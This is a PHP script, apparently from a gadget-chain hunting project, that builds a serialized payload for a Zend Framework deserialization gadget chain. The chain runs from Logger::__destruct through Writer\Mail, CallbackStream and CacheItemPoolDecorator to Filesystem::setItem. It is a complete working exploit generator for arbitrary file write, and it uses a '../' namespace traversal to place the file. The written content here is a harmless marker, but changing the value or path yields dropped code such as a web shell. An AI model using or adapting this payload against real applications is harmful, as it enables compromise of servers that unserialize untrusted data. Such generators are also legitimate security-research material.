<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: fw-3
 * chain: Zend\Log\Logger::__destruct → Logger::__destruct -> Writer\Mail::shutdown -> implode(eventsToMail) -> CallbackStream::__toString -> CacheItemPoolDecorator::commit -> save -> Filesystem::setItem -> putFileContent → exh/tests/fw-3.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-3.php > payload.ser
 */

namespace Zend\Log {
#[\AllowDynamicProperties]
class Logger {
    public $priorities;
    public $writers;
    public $processors;
    public $writerPlugins;
    public $processorPlugins;
}
}

namespace Zend\Log\Writer {
#[\AllowDynamicProperties]
class Mail {
    public $eventsToMail;
    public $mail;
    public $transport;
    public $numEntriesPerPriority;
    public $subjectPrependText;
    public $filterPlugins;
    public $formatterPlugins;
    public $filters;
    public $formatter;
    public $convertWriteErrorsToExceptions;
    public $errorsToExceptionsConversionLevel;
}
}

namespace Zend\Diactoros {
#[\AllowDynamicProperties]
class CallbackStream {
    public $callback;
}
}

namespace Zend\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $storage;
    public $deferred;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $key;
    public $value;
    public $isHit;
    public $expiration;
    public $ttl;
    public $tz;
}
}

namespace Zend\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $capabilityMarker;
    public $options;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $keyPattern;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $suffix;
    public $tagSuffix;
    public $__prioritizedProperties__;
    public $adapter;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $__strictMode__;
}
}

namespace Zend\Mail {
#[\AllowDynamicProperties]
class Message {
    public $body;
    public $headers;
    public $encoding;
}
}

namespace Zend\Mail\Transport {
#[\AllowDynamicProperties]
class InMemory {
    public $lastMessage;
}
}

namespace Zend\Log\Formatter {
#[\AllowDynamicProperties]
class Simple {
    public $format;
    public $dateTimeFormat;
}
}

namespace Zend\Stdlib {
class SplPriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:0:{}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Log\\Logger'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00priorities", "\x00*\x00writers", "\x00*\x00processors", "\x00*\x00writerPlugins", "\x00*\x00processorPlugins"];
setp($v1, "priorities", [0 => "EMERG", 1 => "ALERT", 2 => "CRIT", 3 => "ERR", 4 => "WARN", 5 => "NOTICE", 6 => "INFO", 7 => "DEBUG"]);
$v12 = (new \ReflectionClass('Zend\\Log\\Writer\\Mail'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00*\x00eventsToMail", "\x00*\x00mail", "\x00*\x00transport", "\x00*\x00numEntriesPerPriority", "\x00*\x00subjectPrependText", "\x00*\x00filterPlugins", "\x00*\x00formatterPlugins", "\x00*\x00filters", "\x00*\x00formatter", "\x00*\x00convertWriteErrorsToExceptions", "\x00*\x00errorsToExceptionsConversionLevel"];
$v14 = (new \ReflectionClass('Zend\\Diactoros\\CallbackStream'))->newInstanceWithoutConstructor();
$v14->__props = ["\x00*\x00callback"];
$v16 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred"];
$v17 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00totalSpace", "\x00*\x00lastFileSpecId", "\x00*\x00lastFileSpec", "\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00capabilityMarker", "\x00*\x00options"];
setp($v17, "totalSpace", null);
setp($v17, "lastFileSpecId", "");
setp($v17, "lastFileSpec", "");
setp($v17, "events", null);
setp($v17, "eventHandles", []);
setp($v17, "pluginRegistry", null);
setp($v17, "capabilities", null);
setp($v17, "capabilityMarker", null);
$v26 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v26->__props = ["\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00keyPattern", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00suffix", "\x00*\x00tagSuffix", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00__strictMode__"];
setp($v26, "cacheDir", "/data/phpggc-hunt/projects/zendframework/exh/proof");
setp($v26, "clearStatCache", true);
setp($v26, "dirLevel", 0);
setp($v26, "dirPermission", 448);
setp($v26, "fileLocking", false);
setp($v26, "filePermission", 384);
setp($v26, "keyPattern", "/^[a-z0-9_\\+\\-]*\$/Di");
setp($v26, "namespaceSeparator", "-");
setp($v26, "noAtime", true);
setp($v26, "noCtime", true);
setp($v26, "umask", false);
setp($v26, "suffix", "txt");
setp($v26, "tagSuffix", "tag");
setp($v26, "__prioritizedProperties__", []);
setp($v26, "adapter", null);
setp($v26, "namespace", "../fw-3");
setp($v26, "readable", true);
setp($v26, "ttl", 0);
setp($v26, "writable", true);
setp($v26, "__strictMode__", true);
setp($v17, "options", $v26);
setp($v16, "storage", $v17);
$v48 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v48->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00ttl", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00tz"];
setp($v48, "key", "marker");
setp($v48, "value", "FW3_CALLBACKSTREAM_COMMIT");
setp($v48, "isHit", true);
setp($v48, "expiration", null);
setp($v48, "ttl", null);
setp($v48, "tz", null);
setp($v16, "deferred", ["marker" => $v48]);
setp($v14, "callback", [0 => $v16, 1 => "commit"]);
setp($v12, "eventsToMail", [0 => $v14]);
$v56 = (new \ReflectionClass('Zend\\Mail\\Message'))->newInstanceWithoutConstructor();
$v56->__props = ["\x00*\x00body", "\x00*\x00headers", "\x00*\x00encoding"];
setp($v56, "body", null);
setp($v56, "headers", null);
setp($v56, "encoding", "ASCII");
setp($v12, "mail", $v56);
$v60 = (new \ReflectionClass('Zend\\Mail\\Transport\\InMemory'))->newInstanceWithoutConstructor();
$v60->__props = ["\x00*\x00lastMessage"];
setp($v60, "lastMessage", null);
setp($v12, "transport", $v60);
setp($v12, "numEntriesPerPriority", []);
setp($v12, "subjectPrependText", null);
setp($v12, "filterPlugins", null);
setp($v12, "formatterPlugins", null);
setp($v12, "filters", []);
$v67 = (new \ReflectionClass('Zend\\Log\\Formatter\\Simple'))->newInstanceWithoutConstructor();
$v67->__props = ["\x00*\x00format", "\x00*\x00dateTimeFormat"];
setp($v67, "format", "%timestamp% %priorityName% (%priority%): %message% %extra%");
setp($v67, "dateTimeFormat", "c");
setp($v12, "formatter", $v67);
setp($v12, "convertWriteErrorsToExceptions", true);
setp($v12, "errorsToExceptionsConversionLevel", 2);
setp($v1, "writers", [0 => $v12]);
$v72 = new \Zend\Stdlib\SplPriorityQueue(); // Serializable stub, data embedded in class definition
setp($v1, "processors", $v72);
setp($v1, "writerPlugins", null);
setp($v1, "processorPlugins", null);

echo hunt_ws($v1);
}
